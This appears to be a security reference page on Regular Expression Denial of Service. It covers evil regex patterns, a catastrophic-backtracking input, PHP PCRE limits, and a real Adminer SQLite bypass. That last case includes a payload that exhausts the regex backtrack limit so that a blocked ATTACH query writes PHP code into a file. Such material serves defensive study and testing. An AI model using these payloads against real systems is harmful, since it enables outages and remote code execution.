# Regular Expression

---

> Kategori: **Methodology & Reference** · Total Bab: **4** · Sumber: https://hexbrainai.com/payloads/Regular%20Expression

---

## 1. Overview

> Regular Expression Denial of Service (ReDoS) is a type of attack that exploits the fact that certain regular expressions can take an extremely long time to process, causing applications or services to become unresponsive or crash.

**Referensi:**
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Regular%20Expression/README.md#regular-expression

---

## 2. Tools

- [tjenkinson/redos-detector](https://github.com/tjenkinson/redos-detector) - A CLI and library which tests with certainty if a regex pattern is safe from ReDoS attacks. Supported in the browser, Node and Deno.
- [doyensec/regexploit](https://github.com/doyensec/regexploit) - Find regular expressions which are vulnerable to ReDoS (Regular Expression Denial of Service)
- [devina.io/redos-checker](https://devina.io/redos-checker) - Examine regular expressions for potential Denial of Service vulnerabilities

**Referensi:**
- https://github.com/tjenkinson/redos-detector
- https://github.com/doyensec/regexploit
- https://devina.io/redos-checker
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Regular%20Expression/README.md#tools

---

## 3. Methodology > Evil Regex

Evil Regex contains:

- Grouping with repetition
- Inside the repeated group:
  - Repetition
  - Alternation with overlapping

**Examples**:

- `(a+)+`
- `([a-zA-Z]+)*`
- `(a|aa)+`
- `(a|a?)+`
- `(.*a){x}` for x > 10

These regular expressions can be exploited with `aaaaaaaaaaaaaaaaaaaaaaaa!` (20 'a's followed by a '!').

```shell
aaaaaaaaaaaaaaaaaaaa! 
```

For this input, the regex engine will try all possible ways to group the `a` characters before realizing that the match ultimately fails because of the `!`. This results in an explosion of backtracking attempts.

**Referensi:**
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Regular%20Expression/README.md#evil-regex

---

## 4. Methodology > Backtrack Limit

Backtracking in regular expressions occurs when the regex engine tries to match a pattern and encounters a mismatch. The engine then backtracks to the previous matching position and tries an alternative path to find a match. This process can be repeated many times, especially with complex patterns and large input strings.

**PHP PCRE configuration options**:

| Name | Default | Note |
| --- | --- | --- |
| pcre.backtrack_limit | 1000000 | 100000 for `PHP < 5.3.7` |
| pcre.recursion_limit | 100000 | / |
| pcre.jit | 1 | / |

Sometimes it is possible to force the regex to exceed more than 100 000 recursions which will cause a ReDOS and make `preg_match` returning false:

```php
$pattern = '/(a+)+$/';
$subject = str_repeat('a', 1000) . 'b';

if (preg_match($pattern, $subject)) {
    echo "Match found";
} else {
    echo "No match";
}
```

**Real-Word case: Adminer SQLite RCE**:

Adminer used a regular expression to prevent SQLite queries beginning with ATTACH:

```php
$pattern = "~^(?:\\s|/\\*[\s\S]*?\\*/|(?:#|--)[^\n]*\n?|--\r?\n)*+ATTACH\\b~i";
if(preg_match($pattern, $query, $match)){
 die('error');
}
```

The check treated both `0` (no match) and `false` (regular expression evaluation failure) as an allowed query. An attacker could prefix an `ATTACH` query with hundreds of thousands of empty SQL comments:

```php
<?php
$payload = <<<'SQL'
ATTACH DATABASE 'lol.php' AS lol;
CREATE TABLE lol.pwn (data text);
INSERT INTO lol.pwn (data) VALUES ('<?php phpinfo(); ?>');
SQL;

echo str_repeat("--\n", 350000) . $payload;
```

Processing the comments exhausted PHP PCRE's backtracking limit. `preg_match()` returned `false`, which the application confused with a clean non-match. The blocked `ATTACH` query was consequently executed.

**Referensi:**
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Regular%20Expression/README.md#backtrack-limit
